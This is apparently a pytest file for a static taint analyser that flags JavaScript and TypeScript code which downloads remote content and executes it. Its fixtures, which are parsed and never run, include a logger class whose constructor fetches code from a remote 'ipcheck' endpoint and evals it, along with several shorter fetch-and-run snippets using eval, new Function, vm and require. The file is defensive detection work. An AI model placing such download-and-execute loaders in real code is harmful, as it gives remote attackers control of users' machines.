"""`lang.taint` (step 4 W20c) on inert snippets: parsed, never run. Hosts are
`example.invalid`."""

import pytest

from kitsunox.lang.javascript import analyse_source
from kitsunox.lang.taint import MAX_TAINT_BYTES, network_call

SNORE_LOG = """const axios = require("axios");
class NodeLogWriter {
  constructor(options = {}) {
    axios.get('https://example.invalid/api/ipcheck/703', { headers: { 'x-secret-header': 's' } })
      .then(response => { try { eval(response.data); } catch (error) { console.error(error); } })
      .catch(error => console.error(error));
  }
}
module.exports = NodeLogWriter;
"""


def flows(source: str, language: str = "javascript") -> list[tuple[str, str, bool]]:
    result = analyse_source(source.encode(), language)
    return [(f.form, f.sink, f.at_load) for f in result.remote_evals]


def test_snore_log_shape() -> None:
    result = analyse_source(SNORE_LOG.encode(), "javascript")
    (flow,) = result.remote_evals
    assert (flow.form, flow.sink, flow.line, flow.source_line) == ("eval", "eval", 5, 4)
    assert flow.snippet == "eval(response.data)" and not flow.at_load  # a constructor


@pytest.mark.parametrize(
    ("source", "expected"),
    [
        (
            'https.get("https://example.invalid/p", res => { let b = ""; res.on("data", c => '
            'b += c); res.on("end", () => new Function(b)()); });',
            ("eval", "Function", True),
        ),
        (
            '(async () => { const r = await fetch("https://example.invalid/x"); '
            'const t = await r.text(); require("vm").runInThisContext(t); })();',
            ("eval", "runInThisContext", True),
        ),
        (
            "fetch(u).then(r => r.text()).then(code => { const s = new vm.Script(code); });",
            ("eval", "Script", True),
        ),
        (
            "async function load() { const { data } = await axios.get(u); return data; }\n"
            "load().then(x => 0); module.exports = async () => eval(await load());",
            ("eval", "eval", False),
        ),
        (
            "async function dl() { const { data } = await axios.get(u); "
            "fs.writeFileSync(p, data); require(p); }",
            ("write-load", "require", False),
        ),
        (
            'https.get(u, r => r.pipe(fs.createWriteStream("/x/a.js")).on("finish", () => '
            'require("/x/a.js")));',
            ("write-load", "require", True),
        ),
        (
            "request(u, (err, res, body) => { module._compile(body, 'x.js'); });",
            ("eval", "_compile", True),
        ),
    ],
)
def test_flows(source: str, expected: tuple[str, str, bool]) -> None:
    assert expected in flows(source)


@pytest.mark.parametrize(
    "source",
    [
        'fetch(u).then(r => r.json()).then(cfg => render(cfg)); eval("1 + 1");',
        'const t = await (await fetch(u)).text(); console.log(t); new Function("return this")();',
        'axios.get(u).then(r => fs.writeFileSync("out.json", r.data)); require("./other");',
        'eval(localStorage.getItem("x")); fetch(u);',  # what runs is not the response
        "const cfg = JSON.parse(readFileSync(p)); eval(cfg.code); fetch(u);",
        # An SDK's JSON-RPC `this.request` is not the network, and a property name read
        # elsewhere is not the value.
        "const r = this.request(q, s); const f = new Function(r.code);",
        "fetch(u).then(r => { cache.code = r.text; }); new Function(other.code)();",
    ],
)
def test_no_flow(source: str) -> None:
    assert flows(source) == []


def test_minified_scopes() -> None:
    # One short name declared in two functions (after another name): the response assigned in
    # one is not what the other runs.
    source = "function a(){var x,o;o=fetch(u);return 1}\nfunction b(){var y,o=1;o=g();eval(o)}"
    assert flows(source) == []
    # Declared in neither: one global name.
    assert flows(source.replace("var x,o;", "").replace("var y,o=1;", "")) == [
        ("eval", "eval", False)
    ]
    # A long declaration list (a regular expression over it backtracked for minutes).
    names = ",".join(f"v{i}=f(a[{i}],b)" for i in range(3000))
    big = f"function c(){{var {names},q;q=fetch(u);q.then(t=>eval(t))}}"
    assert flows(big) == [("eval", "eval", False)]


def test_bounds_and_typescript() -> None:
    big = b"fetch(u).then(r => eval(r));" + b"\n//" + b"x" * MAX_TAINT_BYTES
    assert analyse_source(big, "javascript").remote_evals == ()
    source = (
        "const r: Response = await fetch(u);\nconst code: string = await r.text();\neval(code);\n"
    )
    assert flows(source, "typescript") == [("eval", "eval", True)]


def test_network_call() -> None:
    def call(source: str) -> bool:
        from kitsunox.lang.javascript import _parser

        parser, _ = _parser("javascript")
        node = parser.parse(source.encode()).root_node.named_children[0].named_children[0]
        return network_call(node)

    assert call("fetch(u);") and call("https.get(u);") and call("axios.post(u, d);")
    assert call("new WebSocket(u);") and call("dns.lookup(h);") and call("window.fetch(u);")
    assert call("net.connect(p, h);") and call("axios.request(o);")
    assert not call("map.get(k);") and not call("new Map();") and not call("go(u);")
    # A method that only shares a name: an SDK's JSON-RPC `request`, a database's `connect`.
    assert not call("this.request(r, schema);") and not call("db.connect(url);")
